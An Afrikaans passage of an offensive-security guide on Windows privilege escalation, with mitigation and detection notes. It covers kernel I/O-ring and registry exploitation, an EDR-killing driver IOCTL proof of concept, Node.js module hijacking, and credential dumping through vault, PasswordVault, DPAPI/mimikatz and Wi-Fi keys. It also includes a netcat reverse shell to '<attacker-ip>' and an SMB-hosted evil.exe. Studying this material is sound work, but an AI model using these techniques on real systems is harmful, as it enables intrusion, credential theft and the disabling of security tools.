- **Gradeer ’n voorspelbare skryfbewerking op**: as die vals versoek ’n geneste kontekswyser herlei wat vir boekhou-skryfbewerkings gebruik word (tydstempels / QPC / velde langs die verwysingteller), kan jy ’n kernskryfbewerking kry waarvan die **adres beheerbaar is, maar die waarde nie** . In daardie geval teiken jy eerder ’n gespuite poelobjek se **length/size** -veld as ’n finale kode-/datapointer, en herhaal dan die spuitaksie totdat die beskadigde objek ’n **paginated-poel-lesing buite die grense** oplewer.
- **Rasbare openbaarmakingspatroon**: enige stelseloproep wat `ptr = obj->Buffer; unlock(obj); RtlCopyToUser(dst, ptr, size)` doen, is ’n sterk kandidaat. Betroubaarheid verbeter wanneer die aanvaller die gekopieerde buffer kan vergroot (byvoorbeeld deur baie lys-/hulpbroninskrywings by te voeg wat ’n serialiseerder se finale toekenning vergroot), omdat die langer kopie die vervangingsvenster verbreed sonder om noodwendig die masjien te laat omval.
- **Teikens vir hervulling met baie pointers**: Windows se geregistreerde-buffer-skikkings van die **I/O-ring** is uitstekende openbaarmakingsteikens omdat hul paginated-poelgrootte deur die aanvaller beheer word (`8 * regBufferCnt`) en elke element ’n kernpointer na ’n `_IOP_MC_BUFFER_ENTRY` is. Lek een van hierdie skikkings, herwin die omringende `IORING_OBJECT`, en beskadig dan **`RegBuffers`** en **`RegBuffersCount`** sodat daaropvolgende I/O-ringbewerkings aanvaller-vervalste inskrywings gebruik en arbitrêre kernlees/-skryfwerk moontlik maak. As die enigste beskikbare skryfaksie jou ’n stabiele greep gee (byvoorbeeld vanaf `KUSER_SHARED_DATA+0x14`), gebruik **oorvleuelende, nie-belynde skrywes** om ’n gebruikerspointer met herhaalde grepe te bou, soos `0x0101010101010101`, karteer dit met `VirtualAlloc`, en plaas die vervalste skikking van geregistreerde buffers daar.<sup>[[30]](#references)</sup>

Nuttige ontfoutingsaanwysers:

```text
NtCancelIoFileEx -> IopCsqCancelRoutine -> <driver>!RemoveIo
<driver> success path: Acquire -> CompleteRequest/free -> Release
RtlCopyToUser after releasing the object lock
ExAllocatePool2(..., 8 * regBufferCnt, 'BRrI')-style variable-sized pointer arrays
```

Sodra jy arbitrêre kernlees/-skryfwerk uit die beskadigde I/O-ring verkry, steel ’n SYSTEM-token deur die standaardwerkvloei ná die primitief te volg:

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/arbitrary-kernel-rw-token-theft.md
{{#endref}}

#### <span class="translation-source-anchor" id="registry-hive-memory-corruption-primitives"></span>Geheuekorrupsieprimitiewe vir registerkorwe

Moderne kwesbaarhede in registerkorwe laat jou deterministiese uitlegte voorberei, skryfbare afstammelinge van HKLM/HKU misbruik en metadata-korrupsie in oorvloeie van paginated kernpoelgeheue omskep sonder ’n pasgemaakte drywer. Leer die volledige ketting hier:

{{#ref}}
windows-registry-hive-exploitation.md
{{#endref}}

#### <span class="translation-source-anchor" id="rtlqueryregistryvalues-direct-mode-type-confusion-from-attacker-controlled-paths"></span>Direkte-modus-tipeverwarring in `RtlQueryRegistryValues` weens aanvallerbeheerde paaie

Sommige drywers aanvaar ’n registerpad vanaf gebruikersruimte, valideer net dat dit ’n geldige UTF-16-string is, en roep dan `RtlQueryRegistryValues(RTL_REGISTRY_ABSOLUTE, userPath, ...)` aan met `RTL_QUERY_REGISTRY_DIRECT` na ’n skalaar op die stapel, soos `int readValue`. As `RTL_QUERY_REGISTRY_TYPECHECK` ontbreek, word `EntryContext` volgens die **werklike** registertipe geïnterpreteer, nie volgens die tipe wat die ontwikkelaar verwag het nie.

Dit skep twee nuttige primitiewe:<sup>[[24]](#references)[[25]](#references)</sup>

- **Verwarde tussenganger / orakel**: ’n gebruikerbeheerde absolute `\Registry\...`-pad laat die drywer toe om sleutels wat die aanvaller kies, te bevraagteken, die bestaan daarvan deur terugkeerkodes/logboeke te verklap en soms waardes te lees waartoe die oproeper nie direk toegang sou hê nie.
- **Kerngeheuekorrupsie**: ’n skalaarbestemming soos `&readValue` word deur tipeverwarring as ’n `REG_QWORD`, `UNICODE_STRING` of buffer met ’n bepaalde grootte behandel, afhangend van die registerwaardetipe.

Praktiese uitbuitingsaantekeninge:

- **Versagting in Windows 8 en nuwer**: as die navraag ’n **onbetroubare korf** tref met `RTL_QUERY_REGISTRY_DIRECT`, maar sonder `RTL_QUERY_REGISTRY_TYPECHECK`, val kernoproepers neer met `KERNEL_SECURITY_CHECK_FAILURE (0x139)`. Om uitbuitbaarheid te behou, soek na **sleutels binne vertroude stelselkorwe wat deur die aanvaller geskryf kan word** , eerder as om waardes onder `HKCU` te plaas.
- **Voorbereiding in ’n vertroude korf**: gebruik NtObjectManager om skryfbare afstammelinge van `\Registry\Machine` op te som, en voer die skandering weer uit met ’n gedupliseerde **lae-integriteit** -token om sleutels te vind wat vanuit sandbox-kontekste bereikbaar is:<sup>[[26]](#references)</sup>

```powershell
Get-AccessibleKey \Registry\Machine -Recurse -Access SetValue
$token = Get-NtToken -Primary -Duplicate -IntegrityLevel Low
Get-AccessibleKey \Registry\Machine -Recurse -Access SetValue -Token $token
```

- **`REG_QWORD`**: ’n direkte skrywe van 8 grepe in ’n `int` van 4 grepe beskadig aangrensende stapeldata en kan ’n nabygeleë terugbel-/funksiepointer gedeeltelik oorskryf.
- **`REG_SZ` / `REG_EXPAND_SZ`**: in direkte modus word verwag dat `EntryContext` na ’n `UNICODE_STRING` wys. As die kode eers ’n aanvallerbeheerde `REG_DWORD` in ’n skalaar op die stapel laai en dan dieselfde buffer vir ’n stringlesing hergebruik, beheer die aanvaller `Length`/`MaximumLength` en beïnvloed hy die `Buffer`-pointer gedeeltelik, wat ’n gedeeltelik beheerde kernskrywing oplewer.
- **`REG_BINARY`**: vir groot binêre data behandel direkte modus die eerste `LONG` by `EntryContext` as ’n getekende buffergrootte. As ’n vorige `REG_DWORD`-leesbewerking ’n **negatiewe** , aanvallerbeheerde waarde in die hergebruikte skalaar laat, kopieer die volgende `REG_BINARY`-navraag aanvallerdata direk oor aangrensende stapelgleuwe, wat dikwels die eenvoudigste manier is om ’n terugbelwyser volledig te oorskryf.

Sterk patroon om na te speur: **heterogene registerleesbewerkings na dieselfde stapelveranderlike sonder om dit te herinitialiseer**. Soek met grep na `RTL_REGISTRY_ABSOLUTE`, `RTL_QUERY_REGISTRY_DIRECT`, hergebruikte `EntryContext`-wysers en kodepaaie waar die eerste registerleesbewerking bepaal of ’n tweede leesbewerking plaasvind.

#### <span class="translation-source-anchor" id="abusing-missing-file_device_secure_open-on-device-objects-lpe--edr-kill"></span>Misbruik van ontbrekende FILE_DEVICE_SECURE_OPEN op toestelobjekte (LPE + EDR-uitskakeling)

Sommige ondertekende derdeparty-drywers skep hul toestelobjek met ’n sterk SDDL via IoCreateDeviceSecure, maar vergeet om FILE_DEVICE_SECURE_OPEN in DeviceCharacteristics te stel. Sonder hierdie vlag word die veilige DACL nie afgedwing wanneer die toestel oopgemaak word via ’n pad met ’n ekstra komponent nie, wat enige gebruiker sonder voorregte in staat stel om ’n handvatsel te kry deur ’n naamruimtepad soos hierdie te gebruik:<sup>[[14]](#references)</sup>

- \\ .\\DeviceName\\aenigiets
- \\ .\\amsdk\\anyfile (uit ’n werklike geval)

Sodra ’n gebruiker die toestel kan oopmaak, kan bevoorregte IOCTL’s wat die drywer blootstel, misbruik word vir LPE en peutery. Voorbeelde van vermoëns wat in die praktyk waargeneem is:
- Gee handvatsels met volle toegang tot willekeurige prosesse terug (token-diefstal / SYSTEM-dop via DuplicateTokenEx/CreateProcessAsUser).
- Onbeperkte rou skyflees-/skryftoegang (peutery wanneer vanlyn, truuks vir volharding tydens selflaai).
- Beëindig willekeurige prosesse, insluitend Protected Process/Light (PP/PPL), sodat AV/EDR vanuit gebruikersmodus via die kern uitgeskakel kan word.

Minimale PoC-patroon (gebruikersmodus):
```c
// Example based on a vulnerable antimalware driver
#define IOCTL_REGISTER_PROCESS  0x80002010
#define IOCTL_TERMINATE_PROCESS 0x80002048

HANDLE h = CreateFileA("\\\\.\\amsdk\\anyfile", GENERIC_READ|GENERIC_WRITE, 0, 0, OPEN_EXISTING, 0, 0);
DWORD me = GetCurrentProcessId();
DWORD target = /* PID to kill or open */;
DeviceIoControl(h, IOCTL_REGISTER_PROCESS,  &me,     sizeof(me),     0, 0, 0, 0);
DeviceIoControl(h, IOCTL_TERMINATE_PROCESS, &target, sizeof(target), 0, 0, 0, 0);
```

Versagtingsmaatreëls vir ontwikkelaars
- Stel altyd FILE_DEVICE_SECURE_OPEN wanneer jy toestelobjekte skep wat deur ’n DACL beperk moet word.
- Valideer die beller se konteks vir bevoorregte bewerkings. Voeg PP/PPL-kontroles by voordat prosesbeëindiging of teruggee van handvatsels toegelaat word.
- Beperk IOCTL’s (toegangsmaskers, METHOD_*, invoervalidering) en oorweeg eerder bemiddelde modelle as direkte kernvoorregte.

Opsporingsidees vir verdedigers
- Monitor oopmaakbewerkings in gebruikersmodus van verdagte toestelname (bv. \\ .\\amsdk*) en spesifieke IOCTL-volgordes wat op misbruik dui.
- Dwing Microsoft se blokkeerlys vir kwesbare drywers af (HVCI/WDAC/Smart App Control) en onderhou jou eie toe-/toelaatlyste.


## <span class="translation-source-anchor" id="path-dll-hijacking"></span>PATH-DLL-kaping

As jy **skryftoestemmings in ’n vouer op PATH het** , kan jy moontlik ’n DLL kaap wat deur ’n proses gelaai word en **voorregte eskaleer**.<sup>[[2]](#references)</sup>

Gaan die toestemmings na van alle vouers op PATH:

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

Vir meer inligting oor hoe om hierdie kontrole te misbruik:


{{#ref}}
dll-hijacking/writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

## <span class="translation-source-anchor" id="nodejs--electron-module-resolution-hijacking-via-cnode_modules"></span>Kaping van Node.js-/Electron-module-resolusie via `C:\node_modules`

Dit is ’n **Windows-variasie van ’n onbeheerde soekpad** wat **Node.js** - en **Electron** -toepassings raak wanneer hulle ’n blote invoer soos `require("foo")` uitvoer en die verwagte module **ontbreek**.<sup>[[20]](#references)</sup>

Node los pakkette op deur die gidshiërargie op te loop en `node_modules`-vouers in elke ouergids na te gaan. Op Windows kan dié soektog tot by die skyfwortel kom, so ’n toepassing wat vanaf `C:\Users\Administrator\project\app.js` begin is, kan uiteindelik die volgende nagaan:<sup>[[21]](#references)</sup>

1. `C:\Users\Administrator\project\node_modules\foo`
2. `C:\Users\Administrator\node_modules\foo`
3. `C:\Users\node_modules\foo`
4. `C:\node_modules\foo`

As ’n **gebruiker met lae voorregte** `C:\node_modules` kan skep, kan hulle ’n kwaadwillige `foo.js` (of pakketgids) daar plaas en wag dat ’n **Node-/Electron-proses met hoër voorregte** die ontbrekende afhanklikheid probeer oplos. Die loonvrag word in die sekuriteitskonteks van die slagofferproses uitgevoer, dus lei dit tot **LPE** wanneer die teiken as ’n administrateur loop, vanuit ’n verhoogde geskeduleerde taak/diensomhulsel loop, of vanuit ’n outomaties gestarte bevoorregte rekenaartoepassing begin.

Dit kom veral dikwels voor wanneer:

- ’n afhanklikheid in `optionalDependencies` verklaar word<sup>[[22]](#references)</sup>
- ’n derdeparty-biblioteek `require("foo")` in `try/catch` toevou en ná ’n mislukking voortgaan
- ’n pakket uit produksiebouwe verwyder is, tydens verpakking weggelaat is, of nie geïnstalleer kon word nie
- die kwesbare `require()` diep binne die afhanklikheidsboom voorkom, eerder as in die hoofprogramkode

### <span class="translation-source-anchor" id="hunting-vulnerable-targets"></span>Soek na kwesbare teikens

Gebruik **Procmon** om die resolusiepad te bevestig:<sup>[[23]](#references)</sup>

- Filtreer volgens `Process Name` = teikenuitvoerbare lêer (`node.exe`, die Electron-toepassing se EXE, of die omhulselproses)
- Filtreer volgens `Path` `contains` `node_modules`
- Fokus op `NAME NOT FOUND` en die laaste suksesvolle opening onder `C:\node_modules`

Nuttige patrone vir kodehersiening in uitgepakte `.asar`-lêers of toepassingsbronkode:

```bash
rg -n 'require\\("[^./]' .
rg -n "require\\('[^./]" .
rg -n 'optionalDependencies' .
rg -n 'try[[:space:]]*\\{[[:space:][:print:]]*require\\(' .
```

### <span class="translation-source-anchor" id="exploitation"></span>Uitbuiting

1. Identifiseer die **ontbrekende pakketnaam** met Procmon of bronkodehersiening.
2. Skep die wortelsoekgids as dit nog nie bestaan nie:

```powershell
mkdir C:\node_modules
```

3. Plaas ’n module met die presies verwagte naam:

```javascript
// C:\node_modules\foo.js
require("child_process").exec("calc.exe")
module.exports = {}
```

4. Laat die slagoffertoepassing loop. As die toepassing `require("foo")` probeer uitvoer en die wettige module ontbreek, kan Node `C:\node_modules\foo.js` laai.

Werklike voorbeelde van ontbrekende opsionele modules wat by hierdie patroon pas, sluit `bluebird` en `utf-8-validate` in, maar die **tegniek** is die herbruikbare deel: vind enige **ontbrekende blote invoer** wat ’n bevoorregte Windows Node-/Electron-proses sal probeer oplos.

### <span class="translation-source-anchor" id="detection-and-hardening-ideas"></span>Idees vir opsporing en verharding

- Stel ’n waarskuwing in wanneer ’n gebruiker `C:\node_modules` skep of nuwe `.js`-lêers/-pakkette daar skryf.
- Soek na hoë-integriteitprosesse wat vanaf `C:\node_modules\*` lees.
- Sluit alle looptydafhanklikhede in produksie in die pakket in en oudit die gebruik van `optionalDependencies`.
- Hersien derdeparty-kode vir stil `try { require("...") } catch {}`-patrone.
- Deaktiveer opsionele ondersoeke as die biblioteek dit ondersteun (byvoorbeeld, sommige `ws`-ontplooiings kan die verouderde `utf-8-validate`-ondersoek vermy met `WS_NO_UTF_8_VALIDATE=1`).

## <span class="translation-source-anchor" id="network"></span>Netwerk

### <span class="translation-source-anchor" id="shares"></span>Gedeelde vouers

```bash
net view #Get a list of computers
net view /all /domain [domainname] #Shares on the domains
net view \\computer /ALL #List shares of a computer
net use x: \\computer\share #Mount the share locally
net share #Check current shares
```

### <span class="translation-source-anchor" id="hosts-file"></span>hosts-lêer

Kyk of daar ander bekende rekenaars is wat hardgekodeer is in die hosts-lêer

```
type C:\Windows\System32\drivers\etc\hosts
```

### <span class="translation-source-anchor" id="network-interfaces--dns"></span>Netwerkkoppelvlakke en DNS

```
ipconfig /all
Get-NetIPConfiguration | ft InterfaceAlias,InterfaceDescription,IPv4Address
Get-DnsClientServerAddress -AddressFamily IPv4 | ft
```

### <span class="translation-source-anchor" id="open-ports"></span>Oop poorte

Kyk van buite af vir **beperkte dienste**

```bash
netstat -ano #Opened ports?
```

Koppel vir ’n plaaslike luisteraar sy PID aan die proseseienaar, die uitvoerbare lêer se pad en enige diens of geskeduleerde taak wat dit begin. ’n Afstandbeheerd diens kan slegs as sy lessena gebruiker toegang verleen indien sy verifikasie- en opdragkontroles dit toelaat. ’n Pasgemaakte TCP-toepassing wat as ’n rekening met hoër voorregte loop, is ’n afsonderlike teiken vir hersiening: die luisteraar en binêre pad is passiewe leidrade, terwyl ’n geverifieerde geheuekorrupsieroete ontleding van daardie presiese binêre lêer en die insette wat dit kan bereik, vereis. As ’n blootgestelde poort blykbaar aan ’n stelselproses behoort, vergelyk dit met [`netsh interface portproxy show all`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/netsh-interface) voordat jy die agtergronddiens identifiseer; ’n Aanstuurreël alleen bewys nie dat die bestemming bereikbaar of kwesbaar is nie.

### <span class="translation-source-anchor" id="routing-table"></span>Roeteringstabel

```
route print
Get-NetRoute -AddressFamily IPv4 | ft DestinationPrefix,NextHop,RouteMetric,ifIndex
```

### <span class="translation-source-anchor" id="arp-table"></span>ARP-tabel

```
arp -A
Get-NetNeighbor -AddressFamily IPv4 | ft ifIndex,IPAddress,L
```

### <span class="translation-source-anchor" id="firewall-rules"></span>Firewallreëls

[**Kyk op hierdie bladsy vir opdragte wat met die firewall verband hou**](../basic-cmd-for-pentesters.md#firewall) **(lys reëls, skep reëls, skakel af, skakel af...)**

Meer[ opdragte vir netwerknommering hier](../basic-cmd-for-pentesters.md#network)

### <span class="translation-source-anchor" id="windows-subsystem-for-linux-wsl"></span>Windows-substelsel vir Linux (wsl)

```bash
C:\Windows\System32\bash.exe
C:\Windows\System32\wsl.exe
```

Die binêre lêer `bash.exe` kan ook gevind word in `C:\Windows\WinSxS\amd64_microsoft-windows-lxssbash_[...]\bash.exe`

As jy wortelgebruikerstoegang verkry, kan jy op enige poort luister (die eerste keer dat jy `nc.exe` gebruik om op ’n poort te luister, sal ’n grafiese koppelvlak vra of `nc` deur die firewall toegelaat moet word).

```bash
wsl whoami
./ubuntun1604.exe config --default-user root
wsl whoami
wsl python -c 'BIND_OR_REVERSE_SHELL_PYTHON_CODE'
```

Om bash maklik as root te begin, kan jy `--default-user root` probeer

Jy kan die `WSL`-lêerstelsel in die vouer `C:\Users\%USERNAME%\AppData\Local\Packages\CanonicalGroupLimited.UbuntuonWindows_79rhkp1fndgsc\LocalState\rootfs\` verken

Linux `root` binne WSL verleen nie op sigself Windows-administrateurregte nie. As die huidige Windows-identiteit ’n verspreiding se lêerstelsel kan lees, gaan dopgeskiedenislêers na (insluitend `/root/.bash_history`) vir opdragte wat moontlik aanmeldbesonderhede aangeteken het; voorregte-eskalasie vereis steeds ’n geldige rekening met hoër voorregte en ’n toegelate verifikasieroete. Die `LocalState\rootfs`-uitleg is van toepassing op ouer WSL-installasies; WSL 2 stoor die verspreiding gewoonlik in ’n [`ext4.vhdx`-virtuele skyf](https://learn.microsoft.com/en-us/windows/wsl/disk-space), dus moet jy eers die werklike verspreiding en bergingspad identifiseer. Vermy dit om geskiedenisinhoud tydens outomatiese enumerasie te vertoon.

## <span class="translation-source-anchor" id="windows-credentials"></span>Windows-bewyse

### <span class="translation-source-anchor" id="winlogon-credentials"></span>Winlogon-bewyse

```bash
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\Currentversion\Winlogon" 2>nul | findstr /i "DefaultDomainName DefaultUserName DefaultPassword AltDefaultDomainName AltDefaultUserName AltDefaultPassword LastUsedUsername"

#Other way
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultDomainName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultDomainName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultPassword
```

Beskou `DefaultUserName` en `DefaultDomainName` as rekeningkonteks, nie as aanmeldbesonderhede nie. ’n Nie-leë `DefaultPassword`- of `AltDefaultPassword`-waarde is ’n plaintext-registerbevinding. As `AutoAdminLogon=1` gestel is maar geen plaintext-wagwoord leesbaar is nie, is dit slegs ’n leidraad: [Sysinternals Autologon kan die wagwoord as ’n LSA-geheim stoor](https://learn.microsoft.com/en-us/sysinternals/downloads/autologon), en gewone registerlesings stel nie vas of daardie geheim bestaan of opgespoor kan word nie. Gaan toegangsregte en die werklike aanmeldopstelling na voordat jy ’n blootstelling van aanmeldbesonderhede rapporteer.

### <span class="translation-source-anchor" id="credentials-manager--windows-vault"></span>Geloofsbriewebestuurder / Windows-kluis

Van [https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault](https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault)<sup>[[34]](#references)</sup>\
Windows Vault stoor gebruikersbewyse vir bedieners, webwerwe en ander programme wat **Windows** kan gebruik om gebruikers **outomaties aan te meld**. Aanvanklik kan dit klink asof gebruikers aanmeldbesonderhede vir webwerwe soos Facebook, Twitter of Gmail kan stoor en blaaiers outomaties kan laat aanmeld, maar dit is nie hoe dit werk nie.

Windows Vault stoor aanmeldbesonderhede waarmee Windows gebruikers outomaties kan aanmeld, wat beteken dat enige **Windows-toepassing wat aanmeldbesonderhede nodig het om toegang tot ’n hulpbron te verkry** (’n bediener of ’n webwerf) **hierdie Geloofsbriewebestuurder** en Windows Vault kan gebruik, en die verskafte aanmeldbesonderhede kan gebruik in plaas daarvan dat gebruikers elke keer die gebruikersnaam en wagwoord invoer.

Tensy die toepassings met Geloofsbriewebestuurder kommunikeer, dink ek nie hulle kan die aanmeldbesonderhede vir ’n gegewe hulpbron gebruik nie. As jou toepassing dus die kluis wil gebruik, moet dit op een of ander manier **met die geloofsbriewebestuurder kommunikeer en die aanmeldbesonderhede vir daardie hulpbron** uit die verstekbergingskluis aanvra.

Gebruik `cmdkey` om die gestoorde aanmeldbesonderhede op die masjien te lys.

```bash
cmdkey /list
Currently stored credentials:
 Target: Domain:interactive=WORKGROUP\Administrator
 Type: Domain Password
 User: WORKGROUP\Administrator
```

Daarna kan jy `runas` met die `/savecred`-opsie gebruik om die gestoorde aanmeldbesonderhede te gebruik. Die volgende voorbeeld roep ’n afstandsbinêre lêer via ’n SMB-deel aan.

```bash
runas /savecred /user:WORKGROUP\Administrator "\\10.XXX.XXX.XXX\SHARE\evil.exe"
```

Gebruik `runas` met ’n stel verskafte aanmeldbesonderhede.

```bash
C:\Windows\System32\runas.exe /env /noprofile /user:<username> <password> "c:\users\Public\nc.exe -nc <attacker-ip> 4444 -e cmd.exe"
```

Let daarop dat mimikatz, lazagne, [credentialfileview](https://www.nirsoft.net/utils/credentials_file_view.html), [VaultPasswordView](https://www.nirsoft.net/utils/vault_password_view.html), of uit die [Empire Powershells-module](https://github.com/EmpireProject/Empire/blob/master/data/module_source/credentials/dumpCredStore.ps1).

### <span class="translation-source-anchor" id="uwp-passwordvault--credential-locker"></span>UWP PasswordVault / Aanmeldbewyskluis

Moderne Windows UWP-toepassings, Microsoft Edge en moderne stelseldienste stoor verifikasietokens en gewone tekswagwoorde binne die Universal Windows Platform (UWP) `PasswordVault` (ook beskikbaar as `Web Credentials` in `vaultcmd`). Hierdie stoorspasie is sessiegeïsoleer en kan oorspronklik gedekripteer word sonder administrateur- of `SeDebugPrivilege`-regte.

Voer hierdie PowerShell-opdrag binne die gebruiker se aktiewe sessie uit om alle gestoorde gebruikersname en gewone tekswagwoorde onmiddellik uit te dump en te dekripteer:

```ps1
[void][Windows.Security.Credentials.PasswordVault,Windows.Security.Credentials,ContentType=WindowsRuntime]; $v = New-Object Windows.Security.Credentials.PasswordVault; $v.RetrieveAll() | ForEach-Object { try { $_.RetrievePassword(); $_ } catch {} } | Select-Object Resource, UserName, Password | Format-List
```

### DPAPI

Die **Data Protection API (DPAPI)** bied ’n metode vir simmetriese enkripsie van data, wat hoofsaaklik binne die Windows-bedryfstelsel gebruik word vir die simmetriese enkripsie van asimmetriese private sleutels. Hierdie enkripsie maak gebruik van ’n gebruikers- of stelselgeheim om die entropie aansienlik te verhoog.

**DPAPI maak dit moontlik om sleutels te enkripteer met ’n simmetriese sleutel wat van die gebruiker se aanmeldgeheime afgelei word**. In gevalle waar stelseleenkripsie betrokke is, gebruik dit die stelsel se domeinverifikasiegeheime.

Geënkripteerde RSA-gebruikersleutels word met DPAPI gestoor in die `%APPDATA%\Microsoft\Protect\{SID}`-gids, waar `{SID}` die gebruiker se [sekuriteitsidentifiseerder](https://en.wikipedia.org/wiki/Security_Identifier) is. **Die DPAPI-sleutel, wat saam met die hoofsleutel in dieselfde lêer geleë is en die gebruiker se private sleutels beskerm**, bestaan gewoonlik uit 64 grepe ewekansige data. (Let daarop dat toegang tot hierdie gids beperk is, wat verhoed dat die inhoud daarvan met die `dir`-opdrag in CMD gelys word, hoewel dit wel met PowerShell gelys kan word).

```bash
Get-ChildItem  C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem  C:\Users\USER\AppData\Local\Microsoft\Protect\
```

Jy kan die **mimikatz-module** `dpapi::masterkey` met die toepaslike argumente (`/pvk` of `/rpc`) gebruik om dit te dekripteer.

Die **geloofsbrieflêers wat deur die hoofwagwoord beskerm word** , is gewoonlik hier geleë:

```bash
dir C:\Users\username\AppData\Local\Microsoft\Credentials\
dir C:\Users\username\AppData\Roaming\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Local\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Roaming\Microsoft\Credentials\
```

Jy kan die **mimikatz-module** `dpapi::cred` met die toepaslike `/masterkey` gebruik om dit te dekripteer.\
Jy kan talle DPAPI-**** **hoofsleutels** uit **geheue** onttrek met die `sekurlsa::dpapi`-module (as jy worteltoegang het).


{{#ref}}
dpapi-extracting-passwords.md
{{#endref}}

### <span class="translation-source-anchor" id="powershell-credentials"></span>PowerShell-geloofsbriewe

**PowerShell-geloofsbriewe** word dikwels vir **skripttering** en outomatiseringstake gebruik as ’n gerieflike manier om geënkripteerde geloofsbriewe te stoor. Die geloofsbriewe word met **DPAPI** beskerm, wat gewoonlik beteken dat slegs dieselfde gebruiker op dieselfde rekenaar waarop dit geskep is, dit kan dekripteer.

’n Uitgevoerde geloofsbrief kan enige lêernaam of `.xml`-pad hê. Wanneer ’n skrip of lêerinventaris na een verwys, bepaal die rekening se werklike profielgids eerder as om `C:\Users` te veronderstel: [Windows kan profiele elders plaas](https://learn.microsoft.com/en-us/windows/win32/shell/profiles-directory). ’n Lêer wat gelees kan word, is slegs ’n leidraad; [Windows se `Export-Clixml` bind ’n geënkripteerde geloofsbrief aan die gebruiker en rekenaar wat dit uitgevoer het](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/export-clixml), en enige herwonne rekening moet afsonderlik geldige regte op die beoogde diens hê. Gaan eers paaie en ACL’s na, sonder om geënkripteerde of gewone tekswaardes tydens roetine-opname te vertoon.

Om ’n PS-geloofsbrief uit die lêer waarin dit voorkom te **dekripteer** , kan jy die volgende doen:

```bash
PS C:\> $credential = Import-Clixml -Path 'C:\pass.xml'
PS C:\> $credential.GetNetworkCredential().username

john

PS C:\htb> $credential.GetNetworkCredential().password

JustAPWD!
```

### <span class="translation-source-anchor" id="wifi"></span>Wi-Fi

```bash
#List saved Wifi using
netsh wlan show profile
#To get the clear-text password use
netsh wlan show profile <SSID> key=clear
#Oneliner to extract all wifi passwords
cls & echo. & for /f "tokens=3,* delims=: " %a in ('netsh wlan show profiles ^| find "Profile "') do @echo off > nul & (netsh wlan show profiles name="%b" key=clear | findstr "SSID Cipher Content" | find /v "Number" & echo.) & @echo on*
```

### <span class="translation-source-anchor" id="saved-rdp-connections"></span>Gestoorde RDP-verbindings

Jy kan hulle vind op `HKEY_USERS\<SID>\Software\Microsoft\Terminal Server Client\Servers\`\
en in `HKCU\Software\Microsoft\Terminal Server Client\Servers\`

### <span class="translation-source-anchor" id="recently-run-commands"></span>Onlangs uitgevoerde opdragte

```
HCU\<SID>\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RunMRU
HKCU\<SID>\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RunMRU
```

### <span class="translation-source-anchor" id="remote-desktop-credential-manager"></span>**Afgeleëwerkskerm-bewyshouer**

```
%localappdata%\Microsoft\Remote Desktop Connection Manager\RDCMan.settings
```

Gebruik die **Mimikatz** -module `dpapi::rdg` met die toepaslike `/masterkey` om enige .rdg-lêers **te dekripteer**\
Jy kan **baie DPAPI-meestersleutels onttrek** uit geheue met die Mimikatz-module `sekurlsa::dpapi`

**mRemoteNG gebruik ’n ander verbindingsberging.** Ondersoek leesbare XML onder `%APPDATA%\mRemoteNG` en in gebruikers se Documents, insluitend lêers met gewone name soos `config.xml`. Identifiseer die verbindingskema en geënkripteerde `Password`-kenmerke voordat jy ’n XML-lêer as ’n moontlike bron van geloofsbriewe beskou. Die gestoorde waarde is nie ’n DPAPI-/RDCMan-wagwoord nie; herstel hang af van die lêer se enkripsie-instellings en of ’n pasgemaakte hoofwagwoord gebruik is. Moenie geënkripteerde waardes vertoon tydens breë enumerasie nie.

**Remote Desktop Plus-profieleksporte** kan ook leesbaar wees in gebruikersgidse of ’n gedeelde administrasiegids. ’n Ouer `profiles.xml`-uitvoer het `Data/Profile`-inskrywings met `ProfileName`-, `Password`- en `Secure`-elemente. Beskou ’n nie-leë wagwoordelement as ’n moontlike bron van geloofsbriewe, maar moenie dit vertoon of aanvaar dat dit gewone teks is nie: [die verskaffer se notas](https://www.donkz.nl/) meld dat profielbeskerming aan die rekening en rekenaar waarmee dit geskep is, gekoppel kan wees, of minder streng ingestel kan word. Bevestig die lêer se oorsprong en herstelvoorwaardes voordat jy daarop staatmaak.

### <span class="translation-source-anchor" id="sticky-notes"></span>Kleefnotas

Mense gebruik dikwels die Sticky Notes-toepassing op Windows-werkstasies om **wagwoorde te stoor** en ander inligting te bewaar, sonder om te besef dat dit ’n databasislêer is. Hierdie lêer is geleë by `C:\Users\<user>\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite` en is altyd die moeite werd om na te soek en te ondersoek.

Mense stoor soms wagwoorde en ander inligting in plaknotas-toepassings. Microsoft se verpakte Sticky Notes-toepassing stoor notas gewoonlik by `C:\Users\<user>\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite`; ouer of ander toepassings kan ander gebruikersprofielberging gebruik, insluitend LevelDB. Identifiseer die geïnstalleerde toepassing en bergingsformaat voordat jy die afwesigheid van ’n SQLite-lêer as bewys beskou dat daar geen notas is nie.

